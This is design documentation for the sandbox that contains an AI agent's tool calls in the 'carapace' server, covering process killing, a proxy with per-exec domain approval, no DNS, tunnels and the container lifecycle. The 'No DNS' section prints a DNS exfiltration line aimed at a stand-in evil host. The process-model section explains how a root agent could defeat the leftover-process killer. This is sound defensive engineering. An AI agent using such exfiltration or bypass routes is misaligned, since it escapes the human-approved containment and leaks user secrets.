# Sandbox architecture

All agent tool invocations — script execution, shell commands, file operations — run inside a sandboxed container. carapace itself (the server) runs on the host (or in its own container/pod), but every agent action runs inside an isolated container.

## Execution model

Each session resolves to a logical sandbox identified by `sandbox_id`. By default that ID matches the session ID. When the Kubernetes warm pool is enabled, a session may instead claim a prestarted generic sandbox with a unique id such as `pool-3f9c…`, so `sandbox_id` and `session_id` can differ. The sandbox inspector in the web UI surfaces that current `sandbox_id` so claimed warm sandboxes are visible.

The active sandbox provides the agent with a workspace where it can read files, run commands, and interact with skills.

```mermaid
flowchart LR
    subgraph carapace [carapace Server]
        Agent[Agent Tools]
        Proxy[HTTP Forward Proxy]
    end

    subgraph container ["Session Container (Nix image with nix-ld)"]
        Workspace["/workspace/ (git clone, persistent mount)"]
        Skills["/workspace/skills/"]
    end

    subgraph external [Internet]
        APIs[Web / APIs]
    end

    Agent <-->|exec, file ops| container
    container -->|outbound traffic via HTTP_PROXY| Proxy
    Proxy -->|allowed domains only| APIs
```

### Container capabilities

- **Shell access**: The agent runs commands via `exec` (equivalent to `docker exec` / `kubectl exec`)
- **File operations**: `read`, `write`, `str_replace` work directly on the container filesystem
- **Network access**: All outbound traffic goes through the HTTP forward proxy, which lets a domain through only once the sentinel approved it for the running exec
- **Skills**: Every skill is in the cloned knowledge repo; the commands of the skills the session activated with `read_skill` are on `PATH` ([below](#skill-commands-on-path))
- **Workspace files**: `SOUL.md`, `USER.md`, `SECURITY.md` etc. live in the knowledge repo at `/workspace/`. Changes are persisted via `git commit` and `git push`.

### Sandbox image

The official image is built with Nix (`nix/sandbox.nix`) and has no FHS layout: `/bin` holds the tools, `/usr/bin` and `/usr/local/bin` link to it, and everything else lives in `/nix/store`. There is no `apt`; agents use `nix run nixpkgs#…`, `uv` or `npm` to install or run software.

- **nix-ld** sits at the system loader path (`/lib64/ld-linux-x86-64.so.2`, `/lib/ld-linux-aarch64.so.1` on ARM). Dynamically linked downloads, PyPI wheels, and npm addons find their libraries in `/run/current-system/sw/share/nix-ld/lib`: the NixOS default set without systemd, plus ICU, expat, and libffi. No environment variables are involved.
- **Python** is python-build-standalone 3.14, installed as uv's managed default under `/root/.local/share/uv/python` with `python3` in `/root/.local/bin`. `UV_PYTHON_PREFERENCE=only-managed` keeps uv away from Nix interpreters. A Nix-built interpreter bypasses nix-ld and cannot load the native libraries of wheels, so none is on `PATH`; the MCP bridge `mcp` and the tunnel forwarder have their own Nix Python environment outside `PATH`.
- **Node.js 24** with npm, **uv**, Git, curl, jq, ripgrep, the usual base tools, and the sandbox CLIs (`ccred`, `cgate`, `mcp`, the tunnel forwarder `carapace-tunnel`).
- **FHS data files**: a CA bundle at `/etc/ssl/certs/ca-certificates.crt` and `/etc/ssl/cert.pem`, terminfo at `/usr/share/terminfo`, `/etc/fonts/fonts.conf` with DejaVu, and an `en_US.UTF-8` locale archive (`LANG` is `C.UTF-8`).
- **Nix**: single-user as root with flakes enabled, no build sandbox, and its own Nix database, so `nix profile` and `nix-collect-garbage` know the image's paths (which are GC roots). The `nixpkgs` registry entry is the flake's own locked nixpkgs, marked final, and the image ships that source as a valid store path, so `nix run nixpkgs#…` evaluates without downloading nixpkgs. The global flake registry is disabled, because fetching it needs a domain approval. With a builder configured, substitutes come only from the [builder cache](#builder-cache), which also passes `cache.nixos.org` through; without one, Nix substitutes from `cache.nixos.org` through the proxy, after a domain approval. Evaluating nixpkgs peaks around 1.3 GiB, so sandboxes get a 2 GiB memory limit (Docker runtime default and Helm value); the request stays at 128 MiB.

Store and installed packages live in the container layer and are gone when a sandbox is recreated.

### Process model

Grants are scoped to a session, not to a process: while a command runs, the domains and credentials the sentinel approved for it could be used by every process in the sandbox. So carapace keeps one invariant: **whenever it grants anything, no process from an earlier call is still alive in the sandbox.**

- Every `exec` (the agent's commands, but also file reads and writes, uploads and downloads, which all run through it) starts by killing every process in the container except PID 1 (the container's `sleep infinity`). Only then does the exec scope open that its boundary requests are granted to.
- If processes were killed, the agent's `exec` result ends with `Killed N leftover process(es) from earlier commands.` A running [skill profile sync](#skill-commands-on-path) is killed too, but not counted: the agent never started it.
- Background processes therefore do not survive their own `exec`. Within one command they work as usual (`./server & sleep 2; curl localhost:8000; kill %1`); across commands they don't.
- Container operations of a session run one at a time under its exec lock, so the kill never hits another operation midway. Sandbox startup runs under the startup lock instead, which every exec waits for before it kills. Pull and push from the web UI take the lock too and wait while a command runs. A few operations stay outside the lock: the web UI's git status (its read-only commands run alongside a command, a kill only fails that one refresh, and it fetches only when no command runs) and measuring workspace usage on Kubernetes (a killed `df` keeps the previous measurement).

The killer is a bash script run by absolute path (`/bin/bash`, not via `PATH`, whose directories the agent can write to; the runtimes' own `bash -c` wrapper for every exec uses `/bin/bash` too). It counts the live processes, skips zombies (PID 1 never reaps them) and sends `SIGKILL` to all of them in one `kill(-1)` call, which a forking process cannot outrun. It refuses to run if another process in the sandbox is its parent, because `kill(-1)` would take that wrapper down with it.

This guarantees that processes left behind by earlier calls, whether by accident or by a naive script that daemonizes itself, never see a later grant. It is not tamper-proof: the agent is root in the sandbox and can write anywhere, so it can replace `/bin/bash` (the killer's interpreter, and on Kubernetes also the wrapper of every exec) or preload a library through `/etc/ld.so.preload`. An agent that deliberately sets this up can neuter the kill. The planned fix is a static killer binary on a read-only mount, executed by absolute path without a shell ([#538](https://github.com/thiesgerken/carapace/issues/538)).

## Skill commands on PATH

The commands of every skill the session activated with [`read_skill`](skills.md#reading-a-skill-read_skill) are on the agent's `PATH`, as if it sat in a devshell. They come from a Carapace-managed Nix profile, `/nix/var/nix/profiles/carapace/skills`, separate from the agent's own `~/.nix-profile`. Its `bin` is the last `PATH` entry, so a skill command cannot shadow a tool of the image or one the agent installed.

- **What it holds.** The store paths of the session's activated skills, as built by the builder from the owner's head ([skills.md](skills.md#building-skills)). A session that never read a skill has an empty profile. Activating one skill installs only that skill's closure, not every skill of the owner. While a skill's current key builds, or after its rebuild failed, the profile keeps the skill's last succeeded build, so a change to `skills/flake.nix` or its lock, which re-keys every skill, doesn't take the commands off `PATH`. Two activated skills that expose the same command name are both left out, because Nix refuses the whole transaction otherwise; the reason is kept for `read_skill` and `list_skills`. Removing or disabling a skill removes its commands.
- **The sync.** `nix-env -p <profile> -i -r <all paths>` sets the profile to exactly that list in one transaction, substituting missing paths from the builder's cache ([builder.md](builder.md)), and is a no-op when nothing changed. Afterwards it writes a marker, a hash of the list, next to the profile. Profile, marker and store live in the container layer and are gone with the container, like anything the agent installs ad hoc.
- **When.** Every sandbox start, resume or recreation starts a sync, except where the session activated nothing and the sandbox has never synced (it has no marker): a fresh sandbox of a new session starts no `nix-env` at all, while a resumed one with an older profile empties it before its first `exec`. Before every `exec` the leftover-process killer also reports the marker; if it differs from what the activated skills resolve to (a new build of one of them, a pushed change), a sync starts. So a running session gets new commands on its next `exec`, and its workspace copy of a skill may be older than the commands on `PATH`. Nothing waits for a build. The sandbox start does not wait for its sync either, but the first `exec` after a start, resume or recreation does, instead of killing it: until it is done, the sandbox has no skill commands, or those of an old profile, and an agent that knows its skills from the conversation runs them straight away. That wait is bounded at 5 minutes (a measured sync takes about 32 s): a sync that takes longer is killed like any other and starts again behind the `exec`, whose result then says that the skill commands are not on `PATH` yet. Every later `exec` goes straight on. One that fails with "command not found" gets a note: while a background sync runs `nix-env`, that the skill commands are still being installed, otherwise that only activated skills are on `PATH` and `read_skill` comes first. [`read_skill`](skills.md#reading-a-skill-read_skill) activates the skill and waits: for its build, then for a sync of the profile, so its commands are on `PATH` when it returns.
- **The killer.** The sync is an ordinary process, so the killer before an `exec` kills it like any other (except the start's sync, which the first `exec` waits for); there is no exemption that a root agent could borrow. A sync that is still computing its plan is cancelled with it. The server starts the sync again right after the killer. The sync runs code the agent can influence (`/bin/nix-env` and the store live in the writable container layer), so it runs like an `exec`: with the session's env (its proxy and, with a builder configured, `NIX_CONFIG` naming only the builder's cache) and no proxy bypass. `read_skill` runs its sync under the exec lock, so no killer interrupts it. A killed `nix-env` keeps every path it substituted and never switches the profile halfway, so each run continues where the last one stopped and the profile converges. An agent that runs commands back to back holds a background sync off until its first pause; that is accepted. [Measured](https://github.com/thiesgerken/carapace/issues/580#issuecomment-7122272253) with 20 skills on 4 pins (2.3 GB): a sync takes about 32 s, no background sync finishes during a burst of quick commands, and it finishes in the first gap.
- **Disk.** The skill set's store paths take 2 to 8 GB in the container layer. On Kubernetes, sandboxes request `CARAPACE_SANDBOX_K8S_RESOURCE_REQUESTS_EPHEMERAL_STORAGE` (default `2Gi`, Helm `sandbox.resources.requests.ephemeral-storage`); raise it for large skill sets, keeping in mind that every warm-pool and idle sandbox reserves it. A limit (`…_LIMITS_EPHEMERAL_STORAGE`) is off by default, because exceeding it evicts the pod.

`nix shell path:./skills/<name> -c <cmd>` always works as well, evaluating and building in the sandbox: the development loop for changes that are not pushed yet (see [skill flakes](skill-flakes.md#developing-a-skill)).

## Mounts

When a session container is created, the following mounts are configured:

### Docker mode

| Host source                 | Container path | Mode       | Purpose                      |
| --------------------------- | -------------- | ---------- | ---------------------------- |
| `sessions/{sid}/workspace/` | `/workspace/`  | read-write | Persistent session workspace |

### Kubernetes mode (StatefulSet)

Each session gets its own PVC via the StatefulSet's `volumeClaimTemplates`:

| Volume                           | Container path | Mode       | Purpose                      |
| -------------------------------- | -------------- | ---------- | ---------------------------- |
| `session-data` (per-session PVC) | `/workspace/`  | read-write | Persistent session workspace |
| `session-data` (per-session PVC) | `/tmp/`        | read-write | Persistent temp files        |

No shared PVC access — the server's data PVC is `ReadWriteOnce`.

The knowledge repo is cloned directly into `/workspace/` on first start. On container restarts the existing working tree is reused. `/tmp/` is backed by the same per-session PVC via a separate `subPath`, so temp artifacts also survive suspend and resume without provisioning a second claim. To persist changes back to the server, the agent uses `git commit` and `git push` inside `/workspace/`. Every push is evaluated by the security sentinel via a pre-receive hook.

## Network policy

All outbound traffic from sandbox containers is routed through the carapace server's HTTP forward proxy:

- Containers get the proxy URL with the session's credentials in it (`http://<session_id>:<token>@<server>:3128`) in `HTTP_PROXY`, `HTTPS_PROXY`, `ALL_PROXY`, `http_proxy`, `https_proxy`, `PIP_PROXY` and `npm_config_proxy` / `npm_config_https_proxy`. `NO_PROXY` and `no_proxy` exempt the server address and loopback
- No direct internet access — enforced by Docker network isolation or Kubernetes NetworkPolicy
- The proxy authenticates every request by those per-session credentials, which clients send as `Proxy-Authorization: Basic`. Every exec carries the proxy env (`HTTP_PROXY`, `HTTPS_PROXY`, `PIP_PROXY`, `npm_config_proxy`, …), which git, pip, npm and uv read directly; `GIT_HTTP_PROXY_AUTHMETHOD=basic` makes git send the credentials with its first request instead of after the proxy's 407
- The rest of the sandbox env: `GIT_REPO_URL` and `CARAPACE_API_URL` (the sandbox API, with the same credentials), `CARAPACE_SESSION_ID`, and with a builder configured `NIX_CONFIG` ([below](#builder-cache))
- The whole env (`session_env`) comes with each exec and from nowhere else. It holds the session's token, so it is not in the pod or container spec, where everyone who may read pods could see it, and on Kubernetes it travels on the exec's stdin, not in its request URL ([security.md](security.md#session-token))
- No DNS: the sandbox cannot resolve any name itself (see below)

### No DNS from the sandbox

A resolver that forwards external names is a channel past the proxy: `getent hosts $(secret).evil.tld`, or any `getaddrinfo` call inside a script, carries data to whoever runs the authoritative server for `evil.tld`, and the sentinel never sees it. The sandbox needs no DNS:

- It reaches the server by IP, or by the name of a container on its own network. The proxy URL, the git origin (`GIT_REPO_URL`), `CARAPACE_API_URL` and `NO_PROXY` are all built from the [server address](#server-address): the server's IP on the sandbox network (Docker), its ClusterIP (Kubernetes), or `CARAPACE_SANDBOX_SERVER_HOST`.
- pip, uv, npm, git over HTTPS and curl pass the hostname to the proxy.
- [Tunnels](#tunnels) shadow their hosts in `/etc/hosts` with loopback addresses.

How each runtime enforces it:

- **Kubernetes**: the NetworkPolicy blocks DNS along with all other egress except the proxy and the sandbox API. That is the barrier. On top, sandbox pods get `dnsPolicy: None` with `127.0.0.1` as their only nameserver. Nothing listens there, so lookups fail immediately instead of hanging until the blocked kube-dns times out. That setting only rewrites `/etc/resolv.conf`, so it does not stop a query sent straight to a resolver's IP. Without a CNI that enforces the NetworkPolicy the sandbox has direct egress, DNS included (see [kubernetes.md](kubernetes.md#networkpolicy)).
- **Docker**: Docker's embedded DNS (`127.0.0.11`) answers only names on the network itself (other containers) for containers on an `internal` network such as `carapace-sandbox-default`. It does not forward other queries upstream (verified with a packet capture on Docker Engine 29), so carapace configures nothing extra. On another engine version, check that `getent hosts example.com` fails inside a sandbox.

Tools that insist on resolving a hostname locally before they connect fail in the sandbox. Proxy-aware clients are unaffected.

### Domain allowlisting

Domains are granted per exec, never for the whole session. The sentinel evaluates each unknown domain; if it allows one, the domain is added for the current exec call. If escalated, the user decides. Requests of one exec that arrive within a short window are reviewed together, and a decision is reused for the rest of that exec, never for the next one. The `exec` itself is not reviewed: the sandbox is the boundary, and this is where it is crossed. A command can also ask for its domains up front with [`cgate request`](#declaring-needs-up-front-cgate).

The proxy supports exact domain matching (`example.com`) and wildcard matching (`*.example.com`).

### Internal destinations

The proxy connects from the server's network position, where Postgres, Redis, the builder, the Bitwarden proxy, cluster services and your LAN are reachable, some without authentication. So the proxy refuses internal addresses: loopback, private (RFC 1918), link-local, unique-local, CGNAT and other non-global ranges (also when embedded in IPv6 as mapped, NAT64 or 6to4 addresses), the server's own addresses, and the Kubernetes API's service address.

For ordinary proxy traffic, each check must pass. The [builder cache](#builder-cache) has its own route.

```mermaid
---
config:
  flowchart:
    nodeSpacing: 14
    rankSpacing: 34
    padding: 8
---
flowchart TD
    I[Check literal IP] --> G[Domain grant]
    Host[Hostname] --> G
    G -->|IP| A[Check all IPs]
    G -->|Name| DNS[Server DNS]
    DNS --> A
    A -->|All pass| C[Connect by IP]
```

Even a DNS lookup carries the name out, so an unapproved hostname must not reach the resolver. Connecting by address prevents a second DNS answer from swapping in an internal address.

An internal address refusal is a `403` whose body names the settings below but not the internal address, and the session shows it as a refused domain marked *internal*, with that reason, not as a sentinel denial. `cgate request` checks its domains and tunnel hosts the same way: an IP literal before the review, a name right after the sentinel allowed it, so the command fails with this message instead of a bare `403` on its first connection.

Skills that should reach internal hosts anyway, say a homelab, need the operator to allow them:

| Setting | Helm value | Matches |
| --- | --- | --- |
| `CARAPACE_SANDBOX_PROXY_ALLOWED_NETWORKS` | `sandbox.allowedInternalNetworks` | addresses in these CIDRs |
| `CARAPACE_SANDBOX_PROXY_ALLOWED_HOSTS` | `sandbox.allowedInternalHosts` | these host names exactly (case-insensitive, no wildcards), whatever they resolve to |

Both are JSON lists. Allowing a destination only lifts the internal-address block; every domain still needs an approval like any other. For a home network in Docker Compose, in `.env`:

```env
CARAPACE_SANDBOX_PROXY_ALLOWED_NETWORKS=["192.168.178.0/24"]
CARAPACE_SANDBOX_PROXY_ALLOWED_HOSTS=["paperless.home.arpa"]
```

Or in Helm values:

```yaml
sandbox:
  allowedInternalNetworks: ["192.168.178.0/24"]
  allowedInternalHosts: ["paperless.home.arpa"]
```

Prefer exact hosts or narrow CIDRs over your whole LAN, and never allow the cluster's service or pod ranges or the Compose network as a whole: that reopens Redis, Postgres and the builder API to any approved domain that resolves there.

### Builder cache

`cache.carapace.internal` is the one destination the proxy reaches without a domain decision and despite being internal: it maps that name to the [builder's binary cache](builder.md#binary-cache) (`CARAPACE_BUILDER_CACHE_URL`). Only plain-HTTP `GET` and `HEAD` of cache paths pass (`/nix-cache-info`, narinfos, NARs); anything else, and `CONNECT`, is a `403`. So `nix run nixpkgs#hello` costs no sentinel call per download, and the mapping reaches nothing on the builder but the cache.

Sandboxes get the matching Nix settings in `NIX_CONFIG`: the cache as the only substituter, the builder's and the upstreams' public keys as the trusted keys (so an unsigned or wrongly signed path is refused), `max-substitution-jobs = 8`, so the round trips and the builder's disk reads of one path overlap with unpacking another, and `narinfo-cache-negative-ttl = 30`, because Nix otherwise remembers a missing path for an hour. The server fetches the keys from the builder's `/info` whenever it assigns a sandbox to a session, so a builder with a new key is picked up by the next sandbox. With a builder configured but not answering, the sandbox does not start, and the error says so: substituting from anywhere else would quietly put every download behind the domain gate. The agent is root in its sandbox and can override `NIX_CONFIG`. That only changes its own sandbox: any other substituter is an ordinary destination that needs a domain approval.

## Declaring needs up front: `cgate`

For what you're allowing when a command asks for access, see [Why am I being asked?](before-you-chat.md#why-am-i-being-asked).

A command can ask for everything it will need before it starts its work, so the sentinel decides once with the whole `exec` in view instead of once per request. Generated skill wrappers do this; any process may.

```sh
cgate request --domain api.example.com --domain '*.cdn.example.com' \
  --credential personal/api-key --store-path /nix/store/...-my-skill
```

After approval the domains are reachable, the [tunnels](#tunnels) are open and `ccred get` returns the credentials without another review, until the `exec` ends. A domain or credential that was not declared still works: it reaches the sentinel through the proxy or `ccred` as a short follow-up that does not repeat the command. Follow-ups are tracked per `exec`, so the first request of the next `exec` always shows its command, also when parallel tool calls run their `exec`s one after the other. Commands that run in parallel in one `exec` and declare the same needs are reviewed once: the others wait for that review and find everything granted.

A declaration is a batching hint and carries no trust. The sentinel judges it like the single requests, and sees the caller's store path. Whether that path matches what was built for the current head is not checked yet and is reported as unknown. A process in the sandbox can claim any store path; such a check would cover the honest development case, where `nix shell path:./skills/x -c cmd` runs workspace code that differs from the committed skill.

### CLI contract

Wrappers generated by older versions of the Nix helpers call `cgate` from images of newer releases, so this contract only grows:

| | |
| --- | --- |
| Invocation | `cgate request [--domain D]... [--credential VAULT_PATH]... [--oauth VAULT_PATH]... [--tunnel HOST:PORT]... [--store-path PATH]`, or `cgate request --store-path PATH --command NAME` |
| `--domain` | A host name, or `*.` plus a name of at least two labels (`*.example.com`), repeatable. A bare `*`, `*.com`, a URL or a port is rejected. |
| `--credential` | A vault path (`<backend>/<id>`), repeatable. Approved as the password value, the one `ccred get` returns without flags. |
| `--oauth` | The vault path of an OAuth entry, repeatable. Approved as its access token, the one `ccred get --access-token` returns. |
| `--store-path` | The wrapper's own Nix store path, `/nix/store/<32-character hash>-<name>` and nothing after it. Optional; anything else is rejected. |
| `--command` | A skill command by name, from its wrapper, with the wrapper's `--store-path` and nothing else. Carapace takes the command's needs from the [manifest](skill-flakes.md#the-manifest) of the installed build whose package is that store path, or else of the installed build with a command of that name, reviews them like the flags, and `cgate` prints the skill's settings, the command's secrets (fetched with `ccred get`) and its OAuth slots (the entry's vault path, for `ccred get --access-token`) as `export NAME='value'` lines on stdout, for the wrapper to `eval`. A command no built skill of this knowledge repo has is denied. |
| `--tunnel` | `HOST:PORT` with an exact host name (not an IP address) and a port from 1 to 65535, repeatable. Approved like a domain request for that host; open when `cgate` returns. |
| Exit status | `0` approved (also when everything was approved earlier in this `exec`), `1` denied, failed or a tunnel did not open, with the reason on stderr (`error: <reason>`), `2` usage error. |
| Environment | `CARAPACE_API_URL`, set in every sandbox. |

Under the hood `cgate` posts `{"domains": [...], "credentials": [...], "oauth": [...], "tunnels": [...], "store_path": ..., "command": ...}` to `POST /gate` on the sandbox API. The answer is `200` when approved (for `--command` with `{"settings": {NAME: value}, "credentials": {SLOT: vault path}, "oauth": {SLOT: vault path}}`), `403` with the reason as a plain-text body when denied (also when no `exec` is running, or the `exec` ended before the decision), `400` for an invalid request, `404` for an unknown credential and `502` with the forwarder's log when an approved tunnel did not open.

`ccred get <vault_path> --access-token [--refresh]` prints the access token of an OAuth entry (`GET /oauth-token/<vault_path>[?refresh=true]`). Carapace refreshes the entry when the token is about to expire; `--refresh` forces a new one, once per `exec` and entry, for a client whose token was rejected. Any other form of `ccred get` on an OAuth entry fails with status 1: the entry holds the refresh token.

### Tunnels

A client that does not speak HTTP (IMAP, SMTP, a database protocol) cannot use the proxy itself. `cgate request --tunnel imap.example.com:993` gets it a tunnel for the rest of the `exec`:

- The sentinel reviews a tunnel like a domain request for its host, and an approval allows that host as a domain for the `exec`. A tunnel to a host that is already allowed opens without another review: it reaches nothing the `exec` could not reach.
- Before `cgate` returns, the server maps the host to a loopback address of its own in `/etc/hosts` (`127.0.0.2`, `127.0.0.3`, …, one per host, so two hosts can share a port) and starts `/bin/carapace-tunnel` listening there on the tunnel's port. The client connects to `imap.example.com:993` as usual, keeping TLS validation and SNI. Each connection becomes a `CONNECT` through the session proxy, which checks the host like any request.
- While the tunnel is open, the host name points at loopback for every process of the `exec`: connections to the host on any other port are refused, and HTTP clients that honour the proxy keep reaching it through the proxy as before.
- When the `exec` ends, the server stops the forwarders and puts `/etc/hosts` back. Opening and closing take turns, so a tunnel approved while its `exec` ends is never opened (`403`, as for any decision that comes back after its `exec`).
- A tunnel that does not come up within ten seconds fails the request with the forwarder's log (`502`) and closes the other tunnels of the `exec` as well, so a retry starts from scratch. A refused `CONNECT` (denied host, internal address) closes the client's connection; the reason is in the forwarder's log in `/tmp/carapace-tunnels/`, which only the running command can read: the directory goes when the `exec` ends.
- The host must be a name. An IP address is refused (`400`): a client connects to it directly, so no `/etc/hosts` entry could send it through the forwarder.

### MCP

`mcp` is the bridge the commands of [`mcpCommands`](skill-flakes.md#mcp-servers) run, and usable directly. Wrappers depend on its own options and on how a tool is called (`TOOL`, `--list-tools`, `--help`, `--schema`, `--json`), so that part only grows as well. Which flag a property gets follows the server's schema, and the mapping can get better: since an optional scalar and a named enum are plain flags, a call that passed one as JSON (`--mode '"keyword"'`) is refused for an enum and sends the quotes along for a string.

| | |
| --- | --- |
| Server | `--url URL` (streamable HTTP) or `--stdio COMMAND` (run with `bash -c`), exactly one. |
| Credential | For `--url`: `--bearer-env VAR` sends the token in that environment variable, `--oauth VAULT_PATH` an access token from `ccred get --access-token`, with one fresh token after a `401`. |
| `--name NAME` | The server's name in usage and error messages. |
| `--list-tools [--json]` | One line per tool (name, tab, first description line), or names, descriptions and input schemas as JSON. |
| `TOOL --help`, `TOOL --schema` | The tool's flags, or its input JSON Schema. |
| `TOOL [flags]` | One flag per top-level property, named exactly like it. Strings, integers and numbers take a value, booleans are `--flag` or `--no-flag`, an array of scalars repeats its flag, anything else takes a JSON value: literal, `@file`, or `-` for stdin. An optional scalar and a named enum count as scalars however the server's schema spells them (a `$ref` into the schema's own `$defs` or `definitions`, `anyOf`/`oneOf` with a `null` branch, an enum as `enum`, `const` or one alternative per value): `--mode keyword`, not `--mode '"keyword"'`. An enum's flag accepts only its values, and `--help` lists them. `--json BODY` passes the whole argument object instead, and is an error next to any property flag. A required property missing is a usage error. A property whose name is taken (`json`, `schema`, `help`, or the `no-x` of a boolean `x`) gets no flag; `--help` lists it, and it goes in through `--json`. |
| Output | The tool's text content; its structured content as JSON when there is no text. |
| Exit status | `0` success, `1` the call failed or the tool reported an error (on stderr), `2` usage error, also an unknown tool. |

Each call is its own connection, so servers that keep state between calls do not work.

## Container lifecycle

Each new Docker container and Kubernetes pod must pass the [egress self-test](security.md#sandbox-egress-self-test) before the first command. A warm sandbox pays that cost when the pool creates it, not when a session claims it. If the check fails, the server reports the error and discards the new sandbox. A resumed session keeps its workspace. On upgrade, the server replaces containers and pods without the required check on first use.

```mermaid
stateDiagram-v2
    state "Idle: workspace retained" as Idle
    state "Workspace deleted" as Gone
    [*] --> Running: First use
    Running --> Running: Reuse
    Running --> Idle: Docker removes container<br/>Kubernetes scales to 0
    Idle --> Running: Recreate or<br/>scale to 1
    Running --> Gone: /reload
    Idle --> Gone: /reload
    Gone --> Running: Next use,<br/>fresh clone
```

Startup is serialized per session: concurrent callers, such as parallel tool calls in a fresh session, wait for the first one to finish starting the sandbox instead of each claiming or creating their own.

- **Idle timeout**: Configurable (default: 60 min). The Docker bind mounts or the Kubernetes StatefulSet's PVC keep venvs and workspace state across idle timeouts.
- **Warm pool**: If `CARAPACE_SANDBOX_WARM_POOL_SIZE > 0`, carapace maintains that many unattached base-image sandboxes ahead of time. On Kubernetes, new sessions claim one of these warm sandboxes before falling back to cold creation. The claimed sandbox keeps its own unique `sandbox_id` (for example `pool-3f9c…`) while still being attached to the session. Some of the pool can be [hot](#hot-sandboxes): pre-assigned to an active user, with the knowledge repo cloned.
- **Skill profile**: Whenever a sandbox is freshly created, claimed or resumed, whatever triggered it (a command, `read_skill`, a git pull/push from the UI, or starting the sandbox or uploading a file from the web UI), carapace starts the [skill profile sync](#skill-commands-on-path). The same applies when a command finds its container gone and the sandbox is recreated for the retry, even if the runtime has already restarted the container on its own. Nothing else needs restoring: see [Runtime state](#runtime-state).
- **Image changes**: In Docker mode every resume recreates the container, so it always uses the configured `CARAPACE_SANDBOX_BASE_IMAGE`. In Kubernetes mode, stale warm-pool members are replaced and scaled-down session sandboxes switch to the configured image, and the current container command, when they resume; running sandboxes are left alone (see [kubernetes.md](kubernetes.md#changing-the-sandbox-image)).
- **Reset** (`/reload`): Fully destroys the container and workspace (including the PVC in Kubernetes mode) and creates a fresh sandbox with a new git clone on the next command. **Unpushed changes are lost.** To sync the existing clone, use [Pull](git.md#syncing-from-the-ui-and-api).

### Runtime state

Kubernetes may replace a sandbox's pod at any time (eviction, node reboot, OOM kill), keeping its name and PVC but nothing else, and carapace may not notice ([#550](https://github.com/thiesgerken/carapace/issues/550)). So nothing a session depends on lives only in the container layer:

| Where | What |
|---|---|
| Per-exec env (`session_env`) | proxy settings for git, pip, npm and uv, the git author and committer (`GIT_AUTHOR_*`, `GIT_COMMITTER_*`), `NIX_CONFIG`, the session's Git URL and API credentials |
| PVC (`/workspace`, `/tmp`) | the knowledge clone and its commit hook, the agent's files |
| Container layer, reconciled on every exec | the [skill profile](#skill-commands-on-path): each exec reads its marker and resyncs a profile that is behind; when the profile the sandbox last held is gone altogether, the exec waits for it, as the first exec after a start does |
| Container layer, scoped to one exec | tunnel entries in `/etc/hosts` and their forwarders |

What the agent itself writes elsewhere (`~/.ssh`, packages it installs) is lost with the pod.

### Memory and CPU limits

On Docker every sandbox has a fixed memory limit of 2 GiB and no CPU limit. On Kubernetes both come from the configuration (`CARAPACE_SANDBOX_K8S_RESOURCE_LIMITS_MEMORY` and `…_LIMITS_CPU`, Helm `sandbox.resources.limits`). The agent learns about them in two places:

- **System prompt**: names the configured limits and advises to run heavy work one at a time, because exceeding the memory limit can [end the turn](#a-container-that-dies-under-a-command). A limit that is not set is not mentioned. The text only changes with a server restart (see [known breaks](persistent-context.md#known-breaks)).
- **Note after a command**: when the memory use went above half the limit while a command of the `exec` tool ran, its result ends with the peak and the limit, below the output limit's cut. Both values come from the [resource stats](#resource-stats), so the limit is the one the container really has. The peak leaves out all file cache and the kernel's reclaimable slab: an earlier command may have filled them, and the kernel drops them before it kills anything. So it can be lower than the RAM graph, which shows the working set. The stats are sampled every 10 s: a shorter command often gets no sample at all, and a spike between two samples is missed. There is no such note for CPU: nearly every build uses all of it, and that kills nothing.

On Kubernetes, a scaled-down session sandbox takes on the configured resources (requests and limits) when it resumes. Running sandboxes keep theirs, so until their next resume the prompt can name limits they don't have yet. The same goes for a warm-pool member created before the change and the session that claims it: the pool replaces members only when the image changes.

### A container that dies under a command

A command that needs more memory than the sandbox's limit can take the whole container with it. When a command of the agent's `exec` tool ends with exit code 137 (SIGKILL), the runtime checks whether the container is still there. If it is, only the command was killed, and the agent gets an ordinary failed result. On Kubernetes the same check follows a command whose exec connection broke off. If the container is gone, the runtime asks Kubernetes or Docker for the reason (out of memory, evicted, deleted) and the [turn ends](sessions.md#failed-turns) instead of going on or repeating the command. The user reads the reason. The agent finds it in its next turn as the result of the cut-off call, with the command and the last 2000 characters of its output.

On Kubernetes the pod's phase stays `Running` while the kubelet restarts the container, so a sandbox counts as running only when its container does. The next command waits for the new container. An exec the kubelet refuses because no container runs is handled like a missing pod: carapace attaches to the sandbox again and runs the command, which had not started, once more. Everything else that runs in the sandbox (the file tools, a skill's tool listing, the git buttons) reports a dead container as an ordinary failure.

### Hot sandboxes

A hot sandbox is a warm-pool member pre-assigned to a user before any session exists, with the user's knowledge repo already cloned. A new session of that user claims it and only pulls what changed since the clone, instead of cloning from scratch (about 3 s of the cold path). Kubernetes runtime only, like the pool.

- **Knobs.** `CARAPACE_SANDBOX_HOT_MAX_TOTAL` (default `0`, off) is how many pool members may be hot at once; it must not exceed `CARAPACE_SANDBOX_WARM_POOL_SIZE`, which stays the total. `CARAPACE_SANDBOX_HOT_PER_USER` (default `1`) is how many each active user gets, and `CARAPACE_SANDBOX_HOT_ACTIVE_WITHIN_DAYS` (default `7`) is the window: a user with a session active in it counts as active. Active, enabled users with a knowledge repo are served by their most recent session activity until `HOT_MAX_TOTAL` is reached. Inactive users occupy nothing.
- **Assignment.** Every pool pass (at start, every minute and after each claim) labels plain members `carapace.hot=true` for the users that lack one, and clones the user's repo into each with a pre-session token, outside the claim lock, so claims don't wait for clones. A member is claimable once its clone is done. A failed clone destroys the member, and the refill replaces it. When a user drops out of the selection, the hot member is destroyed rather than reused: its workspace holds that user's repo.
- **Pre-session token.** A random token per hot member, bound to that member's id and the user's repo, held in memory only. The clone authenticates with it as Basic credentials `<sandbox id>:<token>` against the [sandbox API](#execution-model)'s Git endpoint, which lets it fetch exactly that repo and nothing else (see [security.md](security.md#hot-sandbox-pre-session-tokens)).
